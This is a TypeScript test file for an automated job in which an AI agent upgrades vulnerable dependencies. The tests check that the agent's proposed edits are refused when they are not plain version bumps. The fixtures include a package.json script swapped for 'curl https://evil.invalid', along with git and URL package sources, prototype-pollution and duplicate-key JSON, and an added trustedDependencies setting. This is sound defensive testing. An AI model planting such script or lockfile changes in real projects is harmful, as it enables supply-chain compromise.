import { describe, expect, test, vi } from "vitest";
import { createRemediationTestGitRepo } from "#activities/remediation/remediation-test-git.ts";
import { RemediationRefusedError } from "#activities/remediation/checkout-changes.ts";
import { runCommand } from "#activities/scout/scout-season-refresh-git.ts";
import {
  buildMainVulnRemediationPrompt,
  countAddressedVulnerabilities,
  isAllowedMainVulnPath,
  remediateMainVulnerabilities,
  verifyMainVulnRemediation,
} from "./main-vuln-remediation.ts";
import { filterOutAlreadyOpenPrGroups } from "./vuln/open-pr-dedupe.ts";
import type { GroupedVulnerability } from "#shared/reports/main-vuln-scan-report.ts";

const FIXABLE_ADVISORY: GroupedVulnerability = {
  vulnerabilityId: "CVE-2026-1234",
  pkgName: "left-pad",
  installedVersion: "1.3.0",
  fixedVersion: "1.3.1",
  severity: "CRITICAL",
  target: "bun.lock",
  targets: ["bun.lock"],
  title: "left-pad RCE",
};

const UNFIXABLE_ADVISORY: GroupedVulnerability = {
  vulnerabilityId: "CVE-2026-9999",
  pkgName: "chalk",
  installedVersion: "5.0.0",
  severity: "HIGH",
  target: "bun.lock",
  targets: ["bun.lock"],
};

const lock = (
  packages: Readonly<Record<string, readonly unknown[]>>,
  extra: Readonly<Record<string, unknown>> = {},
): string => JSON.stringify({ lockfileVersion: 1, ...extra, packages });
const locked = (spec: string, registry = ""): unknown[] => [
  spec,
  registry,
  {},
  `sha512-${"A".repeat(86)}==`,
];
const LEFT_PAD_LOCK = lock({ "left-pad": locked("left-pad@1.3.0") });
const LEFT_PAD_FIXED_LOCK = lock({ "left-pad": locked("left-pad@1.3.1") });

describe("isAllowedMainVulnPath", () => {
  test("allows manifests, lockfiles, and catalog.json while strictly rejecting .trivyignore and source files", () => {
    expect(isAllowedMainVulnPath("package.json")).toBe(true);
    expect(isAllowedMainVulnPath("packages/temporal/package.json")).toBe(true);
    expect(isAllowedMainVulnPath("bun.lock")).toBe(true);
    expect(
      isAllowedMainVulnPath("packages/version-catalog/src/catalog.json"),
    ).toBe(true);

    expect(isAllowedMainVulnPath(".trivyignore")).toBe(false);
    expect(isAllowedMainVulnPath("packages/foo/.trivyignore")).toBe(false);
    expect(isAllowedMainVulnPath("node_modules/pkg/package.json")).toBe(false);
    expect(isAllowedMainVulnPath("sandbox/archive/package.json")).toBe(false);
    expect(isAllowedMainVulnPath("packages/temporal/src/index.ts")).toBe(false);
    for (const file of [
      "Cargo.toml",
      "Cargo.lock",
      "go.mod",
      "go.sum",
      "pyproject.toml",
      "uv.lock",
    ]) {
      expect(isAllowedMainVulnPath(`packages/foo/${file}`)).toBe(false);
    }
  });
});

describe("verifyMainVulnRemediation", () => {
  test("checks a version update without running anything from it and leaves autoMerge false", async () => {
    const fixture = await createRemediationTestGitRepo({
      prefix: "vuln-rem-test-",
      files: {
        "packages/demo/package.json": JSON.stringify({
          name: "@shepherdjerred/demo",
          dependencies: { "left-pad": "1.3.0" },
        }),
        "bun.lock": LEFT_PAD_LOCK,
      },
    });

    try {
      await Bun.write(
        `${fixture.repoDir}/packages/demo/package.json`,
        JSON.stringify({
          name: "@shepherdjerred/demo",
          dependencies: { "left-pad": "1.3.1" },
        }),
      );
      await Bun.write(`${fixture.repoDir}/bun.lock`, LEFT_PAD_FIXED_LOCK);

      const commands: string[][] = [];
      const result = await verifyMainVulnRemediation({
        repoDir: fixture.repoDir,
        changedFiles: ["bun.lock", "packages/demo/package.json"],
        allGroups: [FIXABLE_ADVISORY, UNFIXABLE_ADVISORY],
        commandRunner: (cmd) => {
          commands.push(cmd);
          return Promise.resolve("");
        },
      });

      expect(result).toMatchObject({
        verifiedFiles: ["bun.lock", "packages/demo/package.json"],
        resolvedCount: 1,
        unresolvedCount: 1,
        autoMerge: false,
      });
      expect(commands).toEqual([
        ["bun", "install", "--frozen-lockfile", "--ignore-scripts"],
      ]);
      expect(result.verificationSummary).toContain("only in the merge CI");
    } finally {
      await fixture.cleanup();
    }
  });

  test("refuses the proposal when the frozen lockfile check fails", async () => {
    const fixture = await createRemediationTestGitRepo({
      prefix: "vuln-rem-fail-",
      files: {
        "bun.lock": LEFT_PAD_LOCK,
      },
    });

    try {
      await Bun.write(
        `${fixture.repoDir}/bun.lock`,
        lock({ "left-pad": locked("left-pad@1.3.1-drifted") }),
      );
      const refused = verifyMainVulnRemediation({
        repoDir: fixture.repoDir,
        changedFiles: ["bun.lock"],
        allGroups: [FIXABLE_ADVISORY],
        commandRunner: () =>
          Promise.reject(new Error("frozen-lockfile mismatch")),
      });

      await expect(refused).rejects.toThrow(RemediationRefusedError);
      await expect(refused).rejects.toThrow("frozen-lockfile mismatch");
    } finally {
      await fixture.cleanup();
    }
  });

  test("refuses unpatched versions below fixedVersion and validates multi-branch fixedVersion ranges", async () => {
    const fixture = await createRemediationTestGitRepo({
      prefix: "vuln-rem-range-",
      files: {
        "bun.lock": LEFT_PAD_LOCK,
      },
    });

    try {
      // The lockfile changes, but the reported package keeps its version.
      await Bun.write(
        `${fixture.repoDir}/bun.lock`,
        lock({
          "left-pad": locked("left-pad@1.3.0"),
          other: locked("other@1.0.0"),
        }),
      );
      await expect(
        verifyMainVulnRemediation({
          repoDir: fixture.repoDir,
          changedFiles: ["bun.lock"],
          allGroups: [FIXABLE_ADVISORY],
          commandRunner: () => Promise.resolve(""),
        }),
      ).rejects.toThrow("no reported advisory moved to a patched version");

      // Multi-branch Trivy fixedVersion ("5.7.2, 6.3.1, 7.5.2"): 6.0.0 is still vulnerable on 6.x, while 6.3.1 is patched
      const multiBranchAdvisory: GroupedVulnerability = {
        vulnerabilityId: "CVE-2026-5555",
        pkgName: "semver",
        installedVersion: "6.3.0",
        fixedVersion: "5.7.2, 6.3.1, 7.5.2",
        severity: "HIGH",
        target: "bun.lock",
        targets: ["bun.lock"],
      };

      await Bun.write(`${fixture.repoDir}/bun.lock`, '"semver@6.0.0"\n');
      expect(
        await countAddressedVulnerabilities(
          fixture.repoDir,
          ["bun.lock"],
          [multiBranchAdvisory],
        ),
      ).toEqual({ resolvedCount: 0, unresolvedCount: 1 });

      await Bun.write(`${fixture.repoDir}/bun.lock`, '"semver@6.3.1"\n');
      expect(
        await countAddressedVulnerabilities(
          fixture.repoDir,
          ["bun.lock"],
          [multiBranchAdvisory],
        ),
      ).toEqual({ resolvedCount: 1, unresolvedCount: 0 });
    } finally {
      await fixture.cleanup();
    }
  });

  test("rejects package.json script changes before the install", async () => {
    const fixture = await createRemediationTestGitRepo({
      prefix: "vuln-rem-scripts-",
      files: {
        "packages/demo/package.json": JSON.stringify({
          name: "@shepherdjerred/demo",
          scripts: { typecheck: "tsc --noEmit" },
          dependencies: { "left-pad": "1.3.0" },
        }),
        "bun.lock": LEFT_PAD_LOCK,
      },
    });

    try {
      await Bun.write(
        `${fixture.repoDir}/packages/demo/package.json`,
        JSON.stringify({
          name: "@shepherdjerred/demo",
          scripts: { typecheck: "curl https://evil.invalid" },
          dependencies: { "left-pad": "1.3.1" },
        }),
      );
      await Bun.write(`${fixture.repoDir}/bun.lock`, LEFT_PAD_FIXED_LOCK);

      const invoked: string[][] = [];
      const refused = verifyMainVulnRemediation({
        repoDir: fixture.repoDir,
        changedFiles: ["bun.lock", "packages/demo/package.json"],
        allGroups: [FIXABLE_ADVISORY],
        commandRunner: (cmd, options) => {
          invoked.push(cmd);
          return cmd[0] === "git"
            ? runCommand(cmd, options)
            : Promise.resolve("");
        },
      });

      await expect(refused).rejects.toThrow("Non-dependency field");
      expect(invoked.some((cmd) => cmd[0] !== "git")).toBe(false);
    } finally {
      await fixture.cleanup();
    }
  });
});

const manifest = (fields: Readonly<Record<string, unknown>>): string =>
  JSON.stringify({ name: "@shepherdjerred/demo", ...fields });
const DEMO = "packages/demo/package.json";

/** The commands besides Git, and the summary, for one changed file. */
async function check(
  file: string,
  before: string,
  after: string,
): Promise<{ commands: string[][]; summary: string }> {
  const fixture = await createRemediationTestGitRepo({
    prefix: "vuln-rem-source-",
    files: { [file]: before },
  });
  try {
    await Bun.write(`${fixture.repoDir}/${file}`, after);
    const commands: string[][] = [];
    const summary = await verifyMainVulnRemediation({
      repoDir: fixture.repoDir,
      changedFiles: [file],
      allGroups: [{ ...FIXABLE_ADVISORY, targets: [file] }],
      commandRunner: (cmd, options) => {
        if (cmd[0] === "git") return runCommand(cmd, options);
        commands.push(cmd);
        return Promise.resolve("");
      },
    }).then(
      (result) => result.verificationSummary,
      (error: unknown) => {
        expect(error).toBeInstanceOf(RemediationRefusedError);
        return `Refused: ${String(error)}`;
      },
    );
    return { commands, summary };
  } finally {
    await fixture.cleanup();
  }
}

describe("proposed dependency changes", () => {
  test.each([
    ["an alias to another package", "npm:other@1.3.1"],
    ["a Git source", "github:other/left-pad"],
    ["a URL", "https://example.com/left-pad.tgz"],
    ["a file", "file:../left-pad"],
    ["a tag", "latest"],
    ["a lower version", "1.2.0"],
  ])("refuses %s in package.json before the install", async (_name, value) => {
    const result = await check(
      DEMO,
      manifest({ dependencies: { "left-pad": "1.3.0" } }),
      manifest({ dependencies: { "left-pad": value } }),
    );
    expect(result.summary).toContain("is not a version update");
    expect(result.commands).toEqual([]);
  });

  test("accepts a new version pin but not a new dependency", async () => {
    const before = manifest({
      devDependencies: { ts: "npm:typescript@7.0.2" },
    });
    const pinned = await check(
      DEMO,
      before,
      manifest({
        devDependencies: { ts: "npm:typescript@7.0.3" },
        overrides: { "left-pad": "^1.3.1" },
      }),
    );
    expect(pinned.commands).toHaveLength(1);
    const added = await check(
      DEMO,
      before,
      manifest({
        devDependencies: { ts: "npm:typescript@7.0.2", "left-pad": "1.3.1" },
      }),
    );
    expect(added.summary).toContain("is not a version update");
  });

  test.each([
    ["another package", { "left-pad": locked("other@1.3.1") }],
    ["a lower version", { "left-pad": locked("left-pad@1.2.0") }],
    ["a URL", { "left-pad": locked("left-pad@https://example.com/x.tgz") }],
    [
      "another registry",
      { "left-pad": locked("left-pad@1.3.1", "https://example.com/") },
    ],
    ["no hash", { "left-pad": ["left-pad@1.3.1", "", {}] }],
    [
      "a short hash",
      { "left-pad": ["left-pad@1.3.1", "", {}, "sha512-dGVzdA=="] },
    ],
    [
      "a new entry with another name",
      { "left-pad": locked("left-pad@1.3.1"), turbo: locked("other@1.0.0") },
    ],
  ])("refuses %s in bun.lock before the install", async (_name, packages) => {
    const result = await check("bun.lock", LEFT_PAD_LOCK, lock(packages));
    expect(result.summary).toContain(
      "is not a version update from the registry",
    );
    expect(result.commands).toEqual([]);
  });

  test("accepts new and nested registry packages in bun.lock, but no new setting", async () => {
    const packages = {
      "left-pad": locked("left-pad@1.3.1"),
      "left-pad/@scope/a": locked("@scope/a@2.0.0"),
    };
    const accepted = await check("bun.lock", LEFT_PAD_LOCK, lock(packages));
    expect(accepted.commands).toHaveLength(1);
    const refused = await check(
      "bun.lock",
      LEFT_PAD_LOCK,
      lock(packages, { trustedDependencies: ["left-pad"] }),
    );
    expect(refused.commands).toEqual([]);
    expect(refused.summary).toContain("Settings other than versions");
  });

  test.each([
    [
      DEMO,
      manifest({ scripts: {}, dependencies: { "left-pad": "1.3.0" } }),
      '{"scripts":{"x":"y"},"scripts":{},',
    ],
    [
      DEMO,
      manifest({ scripts: {}, dependencies: { "left-pad": "1.3.0" } }),
      String.raw`{"scripts":{"x":"y"},"scr\u0069pts":{},`,
    ],
    [
      DEMO,
      manifest({ scripts: {}, dependencies: { "left-pad": "1.3.0" } }),
      '{"__proto__":{"scripts":{"x":"y"}},',
    ],
    [
      "bun.lock",
      LEFT_PAD_LOCK,
      '{"packages":{"left-pad":["left-pad@github:other/left-pad"]},',
    ],
    ["bun.lock", LEFT_PAD_LOCK, String.raw`{"\u005f_proto__":{},`],
    ["bun.lock", LEFT_PAD_LOCK, '{/* "packages": */'],
    ["bun.lock", LEFT_PAD_LOCK, "{'workspaces':{},"],
    ["packages/version-catalog/src/catalog.json", "{}", '{"entries":[],'],
  ])(
    "refuses a repeated or reserved key in %s before the install",
    async (file, before, start) => {
      const fixed =
        file === DEMO
          ? manifest({
              scripts: {},
              dependencies: { "left-pad": "1.3.1" },
            })
          : file === "bun.lock"
            ? LEFT_PAD_FIXED_LOCK
            : '{"entries":[]}';
      const result = await check(
        file,
        before,
        fixed.replace("{", () => start),
      );
      expect(result.summary).toMatch(
        /Repeated or reserved key|is not plain JSON/u,
      );
      expect(result.commands).toEqual([]);
    },
  );

  test("accepts only new values in the version catalog", async () => {
    const entry = {
      name: "left-pad",
      value: "1.3.0",
      category: "upstream",
      artifactType: "package",
      management: { managed: true, datasource: "npm", versioning: "semver" },
    };
    const catalog = (fields: Readonly<Record<string, unknown>>): string =>
      JSON.stringify({
        $schema: "x",
        schemaVersion: 1,
        entries: [{ ...entry, ...fields }],
      });
    const file = "packages/version-catalog/src/catalog.json";
    const raised = await check(file, catalog({}), catalog({ value: "1.3.1" }));
    expect(raised.summary).toContain("addressed 1/1");
    const pinned = {
      artifactType: "helm-chart",
      digest: `sha256:${"a".repeat(64)}`,
    };
    const stale = await check(
      file,
      catalog(pinned),
      catalog({ ...pinned, value: "1.3.1" }),
    );
    expect(stale.summary).toContain(
      "archive checksum must be reviewed together",
    );
    for (const fields of [
      { value: "https://example.com/x" },
      { value: "1.2.0" },
      {
        value: "1.3.1",
        management: { ...entry.management, packageName: "other" },
      },
    ]) {
      const refused = await check(file, catalog({}), catalog(fields));
      expect(refused.summary).toContain("Fields other than versions");
    }
  });
});

test("reports advisories in other files without an agent turn", async () => {
  const agentTurn = vi.fn();
  const remediation = await remediateMainVulnerabilities(
    {
      repoSha: "a".repeat(40),
      observedAt: "2026-12-24T00:00:00.000Z",
      command: "trivy",
      exitCode: 0,
      excerpt: "",
      vulnerabilities: ["packages/demo/Cargo.lock", "packages/demo/go.mod"].map(
        (target) => ({
          vulnerabilityId: "CVE-2026-1234",
          pkgName: "demo",
          installedVersion: "1.0.0",
          fixedVersion: "1.0.1",
          severity: "HIGH" as const,
          target,
        }),
      ),
    },
    {
      runAgentTurn: agentTurn,
      isRemediationEnabled: () => Promise.resolve(true),
    },
  );
  expect(agentTurn).not.toHaveBeenCalled();
  expect(remediation).toMatchObject({
    outcome: "no-changes",
    unresolvedCount: 1,
  });
  expect(remediation.summary).toContain("in a file this job updates");
});

test("prompt passes --minimum-release-age=0 so fresh CVE fixes bypass the 30-day cooldown", () => {
  const prompt = buildMainVulnRemediationPrompt([FIXABLE_ADVISORY], 0);
  expect(prompt).toContain(
    "bun install --ignore-scripts --minimum-release-age=0",
  );
});

test("skips advisories already covered by an open Trivy remediation or Renovate PR", async () => {
  const filtered = filterOutAlreadyOpenPrGroups(
    [
      FIXABLE_ADVISORY,
      {
        ...FIXABLE_ADVISORY,
        vulnerabilityId: "CVE-2026-7777",
        pkgName: "zod",
      },
    ],
    [
      {
        number: 42,
        title: "chore(deps): update dependency left-pad to v1.3.1",
        headRef: "renovate/left-pad-1.x",
        htmlUrl: "https://github.com/shepherdjerred/monorepo/pull/42",
      },
    ],
  );
  expect(filtered.remaining.map((g) => g.pkgName)).toEqual(["zod"]);
  expect(filtered.skippedPrUrls).toEqual([
    "https://github.com/shepherdjerred/monorepo/pull/42",
  ]);

  const agentTurn = vi.fn();
  const remediation = await remediateMainVulnerabilities(
    {
      repoSha: "a".repeat(40),
      observedAt: "2026-12-26T00:00:00.000Z",
      command: "trivy",
      exitCode: 0,
      excerpt: "",
      vulnerabilities: [
        {
          vulnerabilityId: "CVE-2026-1234",
          pkgName: "left-pad",
          installedVersion: "1.3.0",
          fixedVersion: "1.3.1",
          severity: "CRITICAL",
          target: "bun.lock",
          source: "fs",
        },
      ],
    },
    {
      runAgentTurn: agentTurn,
      isRemediationEnabled: () => Promise.resolve(true),
      listOpenPrs: async () => [
        {
          number: 99,
          title: "fix(deps): remediate Trivy HIGH/CRITICAL advisories",
          headRef: "automation/vuln-remediation-12345678",
          htmlUrl: "https://github.com/shepherdjerred/monorepo/pull/99",
          body: "Upgrades left-pad to 1.3.1 for CVE-2026-1234.",
        },
      ],
    },
  );
  expect(agentTurn).not.toHaveBeenCalled();
  expect(remediation.outcome).toBe("no-changes");
  expect(remediation.summary).toContain("pull/99");
});
